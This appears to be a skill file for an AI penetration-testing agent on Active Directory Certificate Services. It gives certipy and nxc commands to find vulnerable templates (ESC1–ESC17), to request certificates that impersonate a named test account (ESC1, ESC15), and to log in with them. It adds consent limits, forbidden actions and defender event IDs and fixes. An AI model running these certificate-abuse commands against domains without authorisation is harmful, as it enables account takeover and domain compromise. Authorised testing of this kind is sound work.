---
name: ad-certificates
description: "AD CS, the certificate authority of a Windows domain. Use when certipy or nxc finds a CA, certificate templates, web enrollment (certsrv) or an ESC1 to ESC17 finding, and you must confirm it safely."
metadata:
  user-invocable: "true"
  credit: "written for osm"
---

# Certificate services (AD CS)

A certificate can be a login. Takeover needs four things together: a weak template or CA setting, YOUR right to enroll, a CA that offers the
template, and a DC that accepts the result. certipy is the package certipy-ad. U, P = your account, DC = address of the domain controller.

1. Is there a CA? nxc ldap DC -u U -p P -M adcs   (only lists, rates nothing)
2. certipy find -u U@DOMAIN -p P -dc-ip DC -ns DC -dns-tcp -enabled -vulnerable -stdout
   Look at "User Enrollable Principals": is a group of yours in it? Manager approval or signatures needed? Then it is mostly blocked.
   CA not in scope: add -dc-only; then CA settings (ESC6, 7, 8, 11, 16) can't be judged.
3. What it found
   - ESC1: you write the name, and the certificate is good for login. ESC2, 3: you can enroll for others.
   - ESC4, 7: write rights on a template or the CA. ESC5 (other PKI objects) is not reported by certipy: read those ACLs by hand.
   - ESC8, 11: web or RPC enrollment that accepts relayed logins. ESC15: old (v1) template and a CA without the patch of November 2024.
   - ESC9, 16: no SID in the certificate. ESC6 works only together with one of these. ESC17: you can pose as a server.
4. Prove one, with the user's OK, for a TEST account they name, never the real Administrator or a DC. Its SID:
   nxc ldap DC -u U -p P --query "(sAMAccountName=TESTUSER)" objectSid
   ESC1: certipy req -u U@DOMAIN -p P -dc-ip DC -target CAHOST -ca 'CA NAME' -template TEMPLATE -upn TESTUSER@DOMAIN -sid SID
   Write down the request ID, so that it can be revoked.
5. One login: certipy auth -pfx TESTUSER.pfx -dc-ip DC -no-hash
   -no-hash matters: without it certipy also fetches the account's NT hash, which is as good as its password.

Answers
- "Object SID mismatch" or KDC_ERR_CERTIFICATE_MISMATCH: wrong or missing -sid. updated DCs enforce this since February 2025, and since
  September 2025 it can't be switched off.
- KDC_ERR_PADATA_TYPE_NOSUPP: this DC can't log in by certificate over Kerberos. Not safe yet: certipy auth -pfx FILE -dc-ip DC -ldap-shell
  tries LDAPS. Type nothing there but whoami.
- Request pending: a manager must approve. Ask the user to have it denied.
- CERTSRV_E_TEMPLATE_DENIED: you may not enroll, no finding for this account.

Ask first: any request at all. ESC7 steps (they change the CA).
Never on a live domain
- certipy template -write-default-configuration: it opens the template to every user. For ESC4 the ACL entry is the proof;
  -save-configuration FILE only reads and keeps a copy.
- Changing another account's UPN, restarting the CA, a DCSync "to show impact".

Outside osm: ESC8 and ESC11 need a relay listener on port 445 and a host made to connect to it. Report the setting: enrollment over HTTP, or
HTTPS without channel binding.

Proof: the certipy block of the template with your group in it, the request ID, and one ticket for the test account. Give the serial number and
ask for revocation: the certificate works even after a password change.

Do not report: a CA exists; a template only admins may enroll; a template on no CA; ESC6 alone; ESC15 from the template alone, without the
CA's patch level; ESC17 on a web server template for server admins only.

Seen by defenders / fix
- CA log 4886 (requested), 4887 (issued), 4899 and 4900 (template changed); the requester differs from the subject. DC: 4768 with certificate
  fields, Kdcsvc 39 and 41 (weak or wrong mapping).
- Turn off "Supply in the request" or require approval, narrow the enroll groups, take write rights away, web enrollment off or HTTPS with
  EPA, patch the CA.

## Also: ESC13 to ESC15, NDES
- ESC13: the template's issuance policy has msDS-OIDToGroupLink to a group: who enrolls acts as a member, without being one.
- ESC14: you may write altSecurityIdentities of an account, or it holds a weak mapping (issuer only, subject only, mail): your certificate logs in as it.
- ESC15 (version 1 templates, CVE-2024-49019), test account only: certipy req ... -template NAME -upn TESTUSER@DOMAIN -sid SID
  -application-policies 'Client Authentication'      then certipy auth -pfx F -ldap-shell
- NDES: /certsrv/mscep/mscep.dll?operation=GetCACert answers without a login. /CertSrv/mscep_admin/ shows a one-time enrolment password to whoever may
  open it: try with an ordinary account.
